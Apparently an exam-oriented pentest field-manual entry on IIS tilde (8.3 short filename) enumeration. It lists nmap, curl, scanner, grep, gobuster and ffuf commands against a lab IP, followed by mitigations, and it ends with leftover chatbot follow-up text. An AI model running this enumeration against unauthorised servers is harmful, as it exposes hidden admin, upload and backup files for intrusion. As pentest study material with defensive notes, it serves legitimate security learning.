# 🔠 IIS_Tilde
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ APPS_HUB]]

> [!TLDR]
> **WHEN:** Targeting legacy Microsoft IIS servers (IIS <= 7.5, Windows Server <= 2008) or environments with 8.3 filename generation enabled.
>
> **FLOW:** IDENTIFY IIS VERSION → RUN TILDE SCANNER → EXTRACT PREFIXES → GENERATE CUSTOM WORDLIST → BRUTE FORCE FULL NAMES
>
> **PRIMARY CHECKS:** `IIS-ShortName-Scanner`, `~` character, `gobuster` / `ffuf` with custom wordlists, `.aspx` / `.asp` extensions.
>
> **GOAL:** Uncover hidden files, directories, admin panels, and backup files that are invisible to standard directory brute-forcing by exploiting Windows 8.3 short filename resolution.

---

## 🎯 OBJECTIVE

Exploit the legacy Windows 8.3 short filename feature via IIS. When IIS processes requests containing a tilde (`~`), it behaves differently depending on whether the truncated 8.3 filename exists on the filesystem. By systematically guessing characters, attackers can map out hidden directories and files, ultimately brute-forcing their full names to access sensitive resources.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Identify IIS version and OS via Nmap
nmap -sV -sC -p 80,443 172.16.5.25
# Look for: Microsoft IIS httpd 7.5 (or older) / Windows Server 2008
```

## Manual

### Tilde Vulnerability Verification
```bash
# Test for 8.3 shortname resolution
# Request a non-existent shortname (should return 404)
curl -I "http://172.16.5.25/~a"

# Request a likely existing shortname (e.g., ASPNET_CLIENT)
curl -I "http://172.16.5.25/aspnet~1"
# If it returns 400 Bad Request or 404 (but behaves differently than standard 404), the server is vulnerable.
```

> [!CHECK]  
> **Look for:**
> - IIS versions 7.5 and below (Windows Server 2008 / R2).
> - Directories like `ASPNET~1` or `UPLOAD~1` resolving differently than random strings.
> - Files like `WEB~1.CON` or `TRANSF~1.ASP`.

---

# 🧭 02 — DECISION TREE

```text
                     IIS SERVER IDENTIFIED
                          │
                          ▼
                 Is IIS <= 7.5 / 8.3 Names Enabled?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Run IIS-ShortName-Scanner   Standard Dir Busting
                    │                     (Gobuster/Feroxbuster)
                    ▼
              Extract Discovered Prefixes
              (e.g., TRANSF~1, ADMIN~1)
                    │
                    ▼
              Generate Custom Wordlist
              (grep /usr/share/wordlists for prefix)
                    │
                    ▼
              Brute Force Full Filename
              (Gobuster/ffuf with .aspx/.asp extensions)
                    │
                    ▼
              Access Hidden Resource
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Automated Tilde Scanning

> [!WHEN]  
> You have confirmed the IIS server is vulnerable to 8.3 shortname resolution.

### EXPLOIT
```bash
# Using IIS-ShortName-Scanner (Java)
java -jar iis_shortname_scanner.jar 0 5 http://172.16.5.25/

# Using Python alternative (iis_shortname_scan.py)
python3 iis_shortname_scan.py http://172.16.5.25/
```
*Expected Output:*
```text
[+] Directory: ASPNET~1
[+] Directory: UPLOAD~1
[+] File: TRANSF~1.ASP
```

---

## Attack Vector 2 — Custom Wordlist Generation

> [!WHEN]  
> The scanner reveals a partial filename (e.g., `TRANSF~1`), and you need to find the exact full filename (e.g., `transfer.aspx`).

### EXPLOIT
```bash
# Search SecLists (or standard Linux wordlists) for the discovered prefix
# Example: Prefix is "transf"
egrep -ir '^transf' /usr/share/wordlists/ | sed 's/^[^:]*://' | sort -u > /tmp/custom_iis_list.txt

# Alternative: Use a targeted SecLists wordlist
grep -i '^transf' /opt/useful/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt > /tmp/custom_iis_list.txt
```

---

## Attack Vector 3 — Full Filename Brute-Force

> [!WHEN]  
> You have your custom wordlist and need to discover the exact file and extension.

### EXPLOIT
```bash
# Using Gobuster
gobuster dir -u http://172.16.5.25/ \
           -w /tmp/custom_iis_list.txt \
           -x .aspx,.asp,.txt,.pdf,.config \
           -t 50

# Using ffuf (Faster)
ffuf -u "http://172.16.5.25/FUZZ" \
     -w /tmp/custom_iis_list.txt:FUZZ \
     -ext .aspx,.asp,.txt \
     -mc 200,301,302,403
```
*Expected Output:*
```text
[Status: 200, Size: 4512, Words: 120] transfer.aspx
```

---

# 🧪 04 — VERIFICATION

After discovering the full filename:

```bash
# Verify access to the hidden file
curl -I "http://172.16.5.25/transfer.aspx"
# Expected: HTTP/1.1 200 OK or 403 Forbidden (indicating it exists and is restricted)

# Check for sensitive data or upload functionalities on the discovered page
curl -s "http://172.16.5.25/transfer.aspx" | grep -i "upload\|password\|admin"
```

> [!SUCCESS]  
> You have successfully mapped a hidden file/directory that standard wordlists missed, potentially uncovering an admin panel, file upload portal, or backup configuration.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Tilde enumeration is strictly a read-only reconnaissance technique. No cleanup is required on the target.

### Action
- Delete your local temporary wordlists (`rm /tmp/custom_iis_list.txt`).
- Document the discovered hidden paths in your final report for the client to secure.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
IIS TILDE ENUMERATION
│
├── 1. Fingerprint: Nmap → IIS <= 7.5 / Windows Server 2008
├── 2. Scan: java -jar iis_shortname_scanner.jar 0 5 http://IP/
├── 3. Extract: Note prefixes (e.g., TRANSF~1, BACKUP~1)
├── 4. Wordlist: grep '^transf' /usr/share/wordlists/* > custom.txt
├── 5. Brute Force: gobuster dir -u http://IP/ -w custom.txt -x .aspx,.asp
└── 6. Exploit: Access hidden file (e.g., /transfer.aspx)
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Payload |
|---|---|
| Identify IIS Version | `nmap -sV -p 80 172.16.5.25` |
| Automated Tilde Scan | `java -jar iis_shortname_scanner.jar 0 5 http://IP/` |
| Generate Custom List | `egrep -ir '^prefix' /usr/share/wordlists/* \| sed 's/^[^:]*://' > list.txt` |
| Brute Force Full Name | `gobuster dir -u http://IP/ -w list.txt -x .aspx,.asp,.config` |
| ffuf Full Name | `ffuf -u "http://IP/FUZZ" -w list.txt -ext .aspx,.asp` |
| Manual Test | `curl -I http://IP/~a` (404) vs `curl -I http://IP/aspnet~1` (Different behavior) |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| 8.3 Shortname Resolution | High volume of 404 requests containing `~` | **Disable 8.3 Name Creation:** Run `fsutil behavior set disable8dot3 1` on the Windows Server. |
| Legacy IIS Exploitation | WAF alerts for tilde enumeration patterns | **Upgrade IIS:** Migrate to IIS 8.0+ (Windows Server 2012+) where this vulnerability is patched by default. |
| Hidden File Discovery | Access logs showing requests to obscure `.aspx` files | **Remove Unnecessary Files:** Delete dev, backup, and test files from the webroot; enforce strict ACLs. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Tilde enumeration is the ultimate "hidden in plain sight" technique.** Standard directory brute-forcing relies entirely on the quality of your wordlist. If a developer named a file `TransferUtility_2018.aspx`, `gobuster` will likely miss it. However, IIS will happily resolve `TRANSF~1.ASP`. By chaining the tilde scanner to discover the prefix, and then generating a micro-wordlist to find the exact string, you bypass the limitations of standard wordlists and uncover deeply hidden attack surfaces.

> [!TLDR]  
> **1. Identify Legacy IIS → 2. Run Tilde Scanner → 3. Extract Prefix (e.g., `TRANSF~1`) → 4. Grep Wordlists for Prefix → 5. Brute Force Full Name with Extensions → 6. Exploit Hidden Resource.**

---

This completes the **IIS Tilde Enumeration** entry for your field manual! 

Would you like to proceed to another web enumeration technique (e.g., **Virtual Host Fuzzing**, **API Enumeration**), or move on to a different section like **Active Directory** or **Pivoting**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ APPS_HUB]]  ·  Manual home → [[README]]

